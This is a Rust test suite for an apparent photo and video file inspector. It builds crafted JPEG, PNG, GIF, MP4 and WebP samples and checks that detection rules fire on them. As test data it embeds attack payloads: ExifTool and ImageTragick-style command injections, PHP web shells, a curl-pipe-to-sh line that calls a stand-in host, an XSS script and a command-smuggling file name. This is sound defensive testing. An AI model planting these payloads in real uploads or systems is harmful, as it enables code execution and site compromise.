//! A corpus of crafted photo and video files: known attack patterns, broken
//! structures, and legitimate look-alikes that must not be reported.

use filia_inspect::source::SliceBytes;
use filia_inspect::{Ruleset, analyze};
use std::collections::BTreeSet;

fn crc32(data: &[u8]) -> u32 {
    let mut c = 0xFFFF_FFFFu32;
    for &b in data {
        c ^= u32::from(b);
        for _ in 0..8 {
            c = if c & 1 != 0 {
                0xEDB8_8320 ^ (c >> 1)
            } else {
                c >> 1
            };
        }
    }
    !c
}

fn seg(m: u8, data: &[u8]) -> Vec<u8> {
    let mut v = vec![0xFF, m];
    v.extend_from_slice(&((data.len() + 2) as u16).to_be_bytes());
    v.extend_from_slice(data);
    v
}

/// EXIF (TIFF, little endian) with one ASCII ImageDescription.
fn exif(desc: &[u8]) -> Vec<u8> {
    let mut t = b"Exif\0\0II*\0\x08\0\0\0".to_vec();
    t.extend_from_slice(&1u16.to_le_bytes());
    let mut s = desc.to_vec();
    s.push(0);
    t.extend_from_slice(&0x010Eu16.to_le_bytes());
    t.extend_from_slice(&2u16.to_le_bytes());
    t.extend_from_slice(&(s.len() as u32).to_le_bytes());
    t.extend_from_slice(&26u32.to_le_bytes());
    t.extend_from_slice(&0u32.to_le_bytes());
    t.extend_from_slice(&s);
    t
}

/// A small but structurally complete JPEG.
fn jpeg(extra: &[Vec<u8>]) -> Vec<u8> {
    let mut v = vec![0xFF, 0xD8];
    v.extend(seg(0xE0, b"JFIF\0\x01\x02\0\0\x01\0\x01\0\0"));
    for e in extra {
        v.extend_from_slice(e);
    }
    // tables, frame and scan of a real 8x8 gray JPEG (Pillow, quality 50)
    v.extend(unhex(JPEG_TAIL));
    v
}

const JPEG_TAIL: &[&str] = &[
    "ffdb004300100b0c0e0c0a100e0d0e1211101318281a181616183123251d283a333d3c3933383740485c4e4044574537",
    "38506d51575f626768673e4d71797064785c656763ffc0000b080008000801011100ffc4001f00000105010101010101",
    "00000000000000000102030405060708090a0bffc400b5100002010303020403050504040000017d0102030004110512",
    "2131410613516107227114328191a1082342b1c11552d1f02433627282090a161718191a25262728292a343536373839",
    "3a434445464748494a535455565758595a636465666768696a737475767778797a838485868788898a92939495969798",
    "999aa2a3a4a5a6a7a8a9aab2b3b4b5b6b7b8b9bac2c3c4c5c6c7c8c9cad2d3d4d5d6d7d8d9dae1e2e3e4e5e6e7e8e9ea",
    "f1f2f3f4f5f6f7f8f9faffda0008010100003f002bffd9",
];

fn unhex(parts: &[&str]) -> Vec<u8> {
    let s: String = parts.concat();
    (0..s.len())
        .step_by(2)
        .map(|i| u8::from_str_radix(&s[i..i + 2], 16).unwrap())
        .collect()
}

fn chunk(t: &[u8; 4], d: &[u8]) -> Vec<u8> {
    let mut v = (d.len() as u32).to_be_bytes().to_vec();
    let mut body = t.to_vec();
    body.extend_from_slice(d);
    v.extend_from_slice(&body);
    v.extend_from_slice(&crc32(&body).to_be_bytes());
    v
}

fn png(text: &[u8]) -> Vec<u8> {
    let mut v = b"\x89PNG\r\n\x1a\n".to_vec();
    v.extend(chunk(b"IHDR", &[0, 0, 0, 1, 0, 0, 0, 1, 8, 2, 0, 0, 0]));
    if !text.is_empty() {
        v.extend(chunk(b"tEXt", text));
    }
    v.extend(chunk(
        b"IDAT",
        &[120, 218, 99, 96, 96, 96, 0, 0, 0, 4, 0, 1],
    ));
    v.extend(chunk(b"IEND", &[]));
    v
}

fn gif(comment: &[u8]) -> Vec<u8> {
    let mut v = b"GIF89a\x01\0\x01\0\0\0\0".to_vec();
    if !comment.is_empty() {
        v.extend_from_slice(&[0x21, 0xFE, comment.len() as u8]);
        v.extend_from_slice(comment);
        v.push(0);
    }
    v.extend_from_slice(&[0x2C, 0, 0, 0, 0, 1, 0, 1, 0, 0, 2, 2, 0x4C, 0x01, 0]);
    v.push(0x3B);
    v
}

fn bx(t: &[u8; 4], d: &[u8]) -> Vec<u8> {
    let mut v = ((d.len() + 8) as u32).to_be_bytes().to_vec();
    v.extend_from_slice(t);
    v.extend_from_slice(d);
    v
}

fn mp4(comment: &[u8]) -> Vec<u8> {
    let mut v = bx(b"ftyp", b"isom\0\0\x02\0isomiso2mp41");
    let cmt = bx(b"\xa9cmt", comment);
    v.extend(bx(
        b"moov",
        &[bx(b"mvhd", &[0u8; 100]), bx(b"udta", &cmt)].concat(),
    ));
    v.extend(bx(b"mdat", &[7u8; 4000]));
    v
}

fn webp(extra: &[u8]) -> Vec<u8> {
    let vp8 = [
        b"VP8 ".as_slice(),
        &10u32.to_le_bytes(),
        &[0x30, 1, 0, 0x9d, 1, 0x2a, 1, 0, 1, 0],
    ]
    .concat();
    let mut v = b"RIFF".to_vec();
    v.extend_from_slice(&((4 + vp8.len()) as u32).to_le_bytes());
    v.extend_from_slice(b"WEBP");
    v.extend_from_slice(&vp8);
    v.extend_from_slice(extra);
    v
}

/// Rule ids that fire on `bytes` named `name`.
fn rules_for(name: &str, bytes: &[u8]) -> BTreeSet<String> {
    let rules = Ruleset::bundled();
    let (a, members) = analyze(&mut SliceBytes(bytes), name).unwrap();
    let mut hits = rules.evaluate(&a);
    for m in &members {
        hits.extend(rules.evaluate(&m.analysis));
    }
    hits.into_iter()
        .map(|h| rules.rules[h.rule].info.id.clone())
        .collect()
}

fn set(ids: &[&str]) -> BTreeSet<String> {
    ids.iter().map(|s| s.to_string()).collect()
}

#[test]
fn clean_files_raise_nothing() {
    assert_eq!(
        rules_for(
            "IMG_0001.jpg",
            &jpeg(&[seg(0xE1, &exif(b"Holiday at the lake"))])
        ),
        set(&[])
    );
    assert_eq!(
        rules_for("scan.png", &png(b"Comment\0made with GIMP")),
        set(&[])
    );
    assert_eq!(rules_for("anim.gif", &gif(b"hello")), set(&[]));
    assert_eq!(
        rules_for("clip.mp4", &mp4(b"\0\0\0\x10data\0\0\0\x01\0\0\0\0My trip")),
        set(&[])
    );
    assert_eq!(rules_for("x.webp", &webp(&[])), set(&[]));
}

#[test]
fn disguised_formats() {
    let djvu = b"AT&TFORM\0\0\x01\0DJVUINFO\0\0\0\x0a\0\x01\0\x01\x18\0\x2c\x01\x16\x01ANTa\0\0\0\x20(metadata \"\\c${system('id')};\")";
    assert_eq!(rules_for("invoice.jpg", djvu), set(&["FM-001", "FM-041"]));
    let mvg = b"push graphic-context\nviewbox 0 0 640 480\nfill 'url(https://x.example/\"|ls \"-la)'\npop graphic-context\n";
    assert_eq!(rules_for("cat.jpg", mvg), set(&["FM-002"]));
    let svg = b"<?xml version=\"1.0\"?><svg xmlns=\"http://www.w3.org/2000/svg\"><image href=\"x\"/></svg>";
    assert_eq!(rules_for("logo.png", svg), set(&["FM-002"]));
    // a PDF stub: disguised, and too broken to parse
    assert_eq!(
        rules_for("img.gif", b"%PDF-1.7\n1 0 obj\n<<>>"),
        set(&["FM-003", "FM-079"])
    );
    assert_eq!(
        rules_for("video.mp4", b"MZ\x90\0\x03\0\0\0\x04\0\0\0\xff\xff"),
        set(&["FM-004"])
    );
    // an archive named .jpeg: disguised, an archive, and not opened (off by default)
    assert_eq!(
        rules_for("photo.jpeg", b"PK\x03\x04\x14\0\0\0"),
        set(&["FM-005", "FM-060", "FM-066"])
    );
    // a real PNG named .jpg: harmless, but worth knowing
    assert_eq!(rules_for("holiday.jpg", &png(b"")), set(&["FM-006"]));
    assert_eq!(rules_for("noise.jpg", &[0x42u8; 300]), set(&["FM-007"]));
    // outside the photo/video world the same content is not "disguised"
    assert_eq!(rules_for("manual.pdf", b"%PDF-1.7\n"), set(&["FM-079"]));
}

#[test]
fn appended_payloads() {
    let mut php = gif(b"");
    php.extend_from_slice(b"<?php system($_GET['c']); ?>");
    assert_eq!(
        rules_for("avatar.gif", &php),
        set(&["FM-011", "FM-041", "FM-042"])
    );
    let mut zip = jpeg(&[]);
    zip.extend_from_slice(b"PK\x03\x04\x14\0\0\0\x08\0secret.txt");
    // the appended archive gets its own finding, and one that it was not opened
    assert_eq!(
        rules_for("x.jpg", &zip),
        set(&["FM-012", "FM-060", "FM-066"])
    );
    let mut exe = png(b"");
    exe.extend_from_slice(b"\x7fELF\x02\x01\x01\0\0\0\0\0\0\0\0\0");
    assert_eq!(rules_for("x.png", &exe), set(&["FM-010"]));
    let mut junk = jpeg(&[]);
    junk.extend_from_slice(&[0x8a, 0x13, 0x77, 0x02, 0x99, 0xfe, 0x01, 0x55].repeat(40));
    assert_eq!(rules_for("x.jpg", &junk), set(&["FM-013"]));
    let mut webp_exe = webp(&[]);
    webp_exe.extend_from_slice(b"MZ\x90\0This program cannot be run in DOS mode");
    assert_eq!(rules_for("x.webp", &webp_exe), set(&["FM-010"]));
    // small zero padding after the end is normal
    let mut pad = jpeg(&[]);
    pad.extend_from_slice(&[0u8; 128]);
    assert_eq!(rules_for("x.jpg", &pad), set(&[]));
}

#[test]
fn legitimate_trailers_are_not_reported() {
    // Google motion photo: the video's length is declared in XMP
    let video = mp4(b"\0\0\0\x10data\0\0\0\x01\0\0\0\0clip");
    let xmp = format!(
        "http://ns.adobe.com/xap/1.0/\0<x:xmpmeta><rdf:Description GCamera:MicroVideo=\"1\" GCamera:MicroVideoOffset=\"{}\"/></x:xmpmeta>",
        video.len()
    );
    let mut mp = jpeg(&[seg(0xE1, xmp.as_bytes())]);
    mp.extend_from_slice(&video);
    assert_eq!(rules_for("PXL_20261201.MP.jpg", &mp), set(&[]));
    // Samsung extended data ends with "SEFT"
    let mut sam = jpeg(&[]);
    sam.extend_from_slice(b"\0\0\x0a\0MotionPhoto_Data\0\0\0\0SEFH\0\0\0\0\x20\0\0\0SEFT");
    assert_eq!(rules_for("20261201_101010.jpg", &sam), set(&[]));
    // Xiaomi writes JSON into a metadata field: only noted, as information
    let json = jpeg(&[seg(0xE1, &exif(b"{\"Hdr\":\"on\",\"OpMode\":36}"))]);
    assert_eq!(rules_for("IMG_20261201.jpg", &json), set(&["FM-044"]));
}

#[test]
fn code_in_metadata() {
    let shell = jpeg(&[seg(
        0xE1,
        &exif(b"nice $(curl -s http://x.example/a | sh) pic"),
    )]);
    assert_eq!(rules_for("a.jpg", &shell), set(&["FM-040"]));
    let php = png(b"Comment\0<?php eval($_POST['x']); ?>");
    assert_eq!(rules_for("b.png", &php), set(&["FM-041", "FM-042"]));
    let xss = gif(b"<script>alert(1)</script>");
    assert_eq!(rules_for("c.gif", &xss), set(&["FM-043"]));
    let mp = mp4(b"\0\0\0\x30data\0\0\0\x01\0\0\0\0x; /bin/sh -c 'id'");
    // MP4 named .mov is a normal combination: no mismatch reported
    assert_eq!(rules_for("d.mov", &mp), set(&["FM-040"]));
    let exe = jpeg(&[seg(
        0xEC,
        b"Ducky\0\0MZ\x90\0This program cannot be run in DOS mode",
    )]);
    assert_eq!(rules_for("e.jpg", &exe), set(&["FM-030"]));
    // a file name that runs as a command in old ExifTool
    assert_eq!(rules_for("x.jpg |", &jpeg(&[])), set(&["FM-050"]));
    // ... and such a file is still a photo for the add-on's scope
    assert!(filia_inspect::in_scope(std::path::Path::new(
        "a/photo.jpg |"
    )));
    assert!(!filia_inspect::in_scope(std::path::Path::new(
        "a/notes.txt"
    )));
}

#[test]
fn broken_structures() {
    // a JPEG segment longer than the file
    let mut b = jpeg(&[]);
    b.truncate(30);
    b[22] = 0xFF;
    b[23] = 0xFF;
    assert!(
        rules_for("x.jpg", &b).contains("FM-020"),
        "{:?}",
        rules_for("x.jpg", &b)
    );
    // an MP4 box inside moov claiming more than moov
    let mut m = bx(b"ftyp", b"isom\0\0\x02\0isom");
    let mut inner = bx(b"udta", &[0u8; 16]);
    inner[3] = 200;
    m.extend(bx(b"moov", &inner));
    assert_eq!(rules_for("x.mp4", &m), set(&["FM-020"]));
    // boxes nested 30 levels deep
    let mut deep = bx(b"udta", &[]);
    for _ in 0..30 {
        deep = bx(b"udta", &deep);
    }
    let mut d = bx(b"ftyp", b"isom\0\0\x02\0isom");
    d.extend(bx(b"moov", &deep));
    assert_eq!(rules_for("x.mp4", &d), set(&["FM-021"]));
    // a wrong checksum on a text chunk
    let mut c = png(b"Comment\0hi");
    let i = c.windows(4).position(|w| w == b"tEXt").unwrap() + 4 + 10;
    c[i] ^= 0xFF;
    assert_eq!(rules_for("x.png", &c), set(&["FM-022"]));
    // an interrupted download
    let mut cut = jpeg(&[]);
    cut.truncate(cut.len() - 3);
    assert_eq!(rules_for("x.jpg", &cut), set(&["FM-023"]));
    let mut mcut = mp4(b"");
    mcut.truncate(mcut.len() - 100);
    assert_eq!(rules_for("x.mp4", &mcut), set(&["FM-023"]));
    // a RIFF size beyond the file
    let mut w = webp(&[]);
    w[4] = 0xFF;
    assert_eq!(rules_for("x.webp", &w), set(&["FM-023"]));
    // an EXIF tag pointing beyond its block
    let mut e = exif(b"text");
    e[6 + 8 + 2 + 8] = 0xF0;
    assert!(rules_for("x.jpg", &jpeg(&[seg(0xE1, &e)])).contains("FM-020"));
}

/// Random damage to every sample: the checks must never panic or hang.
#[test]
fn mutated_files_never_break_the_checks() {
    let samples = [
        (
            "a.jpg",
            jpeg(&[seg(0xE1, &exif(b"desc")), seg(0xFE, b"comment")]),
        ),
        ("b.png", png(b"Comment\0text")),
        ("c.gif", gif(b"comment")),
        ("d.mp4", mp4(b"\0\0\0\x10data\0\0\0\x01\0\0\0\0x")),
        ("e.webp", webp(b"EXIF\x10\0\0\0II*\0\x08\0\0\0\0\0\0\0\0\0")),
        ("f.tif", exif(b"desc")[6..].to_vec()),
    ];
    let rules = Ruleset::bundled();
    let mut seed = 0x9E37_79B9_7F4A_7C15u64;
    let mut next = || {
        seed ^= seed << 13;
        seed ^= seed >> 7;
        seed ^= seed << 17;
        seed
    };
    for (name, s) in &samples {
        for round in 0..3000 {
            let mut b = s.clone();
            let edits = 1 + (next() % 6) as usize;
            for _ in 0..edits {
                let i = (next() as usize) % b.len();
                match next() % 4 {
                    0 => b[i] = next() as u8,
                    1 => b[i] = 0xFF,
                    2 => b.truncate(i.max(1)),
                    _ => b.insert(i, next() as u8),
                }
                if b.is_empty() {
                    b.push(0);
                }
            }
            let (a, members) = analyze(&mut SliceBytes(&b), name)
                .unwrap_or_else(|e| panic!("{name} round {round}: {e}"));
            let _ = rules.evaluate(&a);
            for m in &members {
                let _ = rules.evaluate(&m.analysis);
            }
        }
    }
}

/// Opening archives is off by default (it should run in a sandbox first):
/// the archive is reported, the files inside are not looked at.
#[test]
fn archives_are_not_opened_by_default() {
    assert!(!filia_inspect::containers::open());
    let djvu = b"AT&TFORM\0\0\x01\0DJVUINFO\0\0\0\x0a\0\x01\0\x01\x18\0\x2c\x01\x16\x01ANTa\0\0\0\x20(metadata \"\\c${system('id')};\")";
    let mut w = zip::ZipWriter::new(std::io::Cursor::new(Vec::new()));
    w.start_file("scan.jpg", zip::write::SimpleFileOptions::default())
        .unwrap();
    std::io::Write::write_all(&mut w, djvu).unwrap();
    let z = w.finish().unwrap().into_inner();
    let rules = Ruleset::bundled();
    let (a, members) = analyze(&mut SliceBytes(&z), "a.zip").unwrap();
    assert!(members.is_empty());
    let hits = rules.evaluate(&a);
    let ids: Vec<&str> = hits
        .iter()
        .map(|h| rules.rules[h.rule].info.id.as_str())
        .collect();
    // the archive, and (medium) that what is inside was not checked
    assert_eq!(ids, ["FM-060", "FM-066"]);
    assert!(
        hits[1].detail.contains("inspect.open_archives = true"),
        "{}",
        hits[1].detail
    );
}

fn png_with(header: [u8; 13], idat: &[u8]) -> Vec<u8> {
    let mut v = b"\x89PNG\r\n\x1a\n".to_vec();
    v.extend(chunk(b"IHDR", &header));
    v.extend(chunk(b"IDAT", idat));
    v.extend(chunk(b"IEND", &[]));
    v
}

/// An MP4 whose only track is H.264 with this decoder configuration (avcC).
fn mp4_avc(avcc: &[u8]) -> Vec<u8> {
    let mut entry = vec![0u8; 78];
    entry[24..26].copy_from_slice(&64u16.to_be_bytes());
    entry[26..28].copy_from_slice(&64u16.to_be_bytes());
    entry.extend(bx(b"avcC", avcc));
    let mut stsd = vec![0, 0, 0, 0, 0, 0, 0, 1];
    stsd.extend(bx(b"avc1", &entry));
    let stbl = bx(b"stbl", &bx(b"stsd", &stsd));
    let trak = bx(b"trak", &bx(b"mdia", &bx(b"minf", &stbl)));
    let mut m = bx(b"ftyp", b"isom\0\0\x02\0isom");
    m.extend(bx(b"moov", &trak));
    m
}

/// avcC of a 64x64 x264 (High profile) video.
const AVCC: &[&str] =
    &["0164000affe100186764000aacd94426c044000003000400000300283c48965801000668ebe3cb22c0fdf8f800"];

#[test]
fn broken_coded_data() {
    // the real files pass
    assert_eq!(rules_for("x.jpg", &jpeg(&[])), set(&[]));
    let rgb1 = [0, 0, 0, 1, 0, 0, 0, 1, 8, 2, 0, 0, 0];
    let good = [120, 218, 99, 96, 96, 96, 0, 0, 0, 4, 0, 1];
    assert_eq!(rules_for("x.png", &png_with(rgb1, &good)), set(&[]));
    assert_eq!(rules_for("x.mp4", &mp4_avc(&unhex(AVCC))), set(&[]));

    // a quantizer of zero
    let mut j = jpeg(&[]);
    let dqt = j.windows(2).position(|w| w == [0xFF, 0xDB]).unwrap();
    j[dqt + 5] = 0;
    assert_eq!(rules_for("x.jpg", &j), set(&["FM-090"]));
    // data hidden between the last block and EOI
    let mut j = jpeg(&[]);
    let eoi = j.len() - 2;
    j.splice(
        eoi..eoi,
        b"hidden message, not image data!!".iter().copied(),
    );
    assert_eq!(rules_for("x.jpg", &j), set(&["FM-092"]));

    // a bit depth PNG does not have
    let mut bad = rgb1;
    bad[8] = 7;
    assert!(rules_for("x.png", &png_with(bad, &good)).contains("FM-090"));
    // row filter 9
    let f9 = [120, 218, 227, 100, 96, 96, 0, 0, 0, 40, 0, 10];
    assert_eq!(rules_for("x.png", &png_with(rgb1, &f9)), set(&["FM-091"]));
    // 99 rows more than the 1x1 image needs
    let two = [120, 218, 99, 96, 24, 5, 131, 9, 0, 0, 1, 144, 0, 1];
    assert_eq!(rules_for("x.png", &png_with(rgb1, &two)), set(&["FM-092"]));
    // data after the end of the zlib stream (acropalypse)
    let mut tail = good.to_vec();
    tail.extend_from_slice(b"the rest of the uncropped screenshot");
    assert_eq!(rules_for("x.png", &png_with(rgb1, &tail)), set(&["FM-092"]));

    // NAL unit length of 3 bytes
    let mut a = unhex(AVCC);
    a[4] = 0xFE;
    assert_eq!(rules_for("x.mp4", &mp4_avc(&a)), set(&["FM-090"]));
    // an SPS that does not parse
    let mut a = unhex(AVCC);
    a[12..15].copy_from_slice(&[0xFF, 0xFF, 0xFF]);
    assert_eq!(rules_for("x.mp4", &mp4_avc(&a)), set(&["FM-090"]));
}
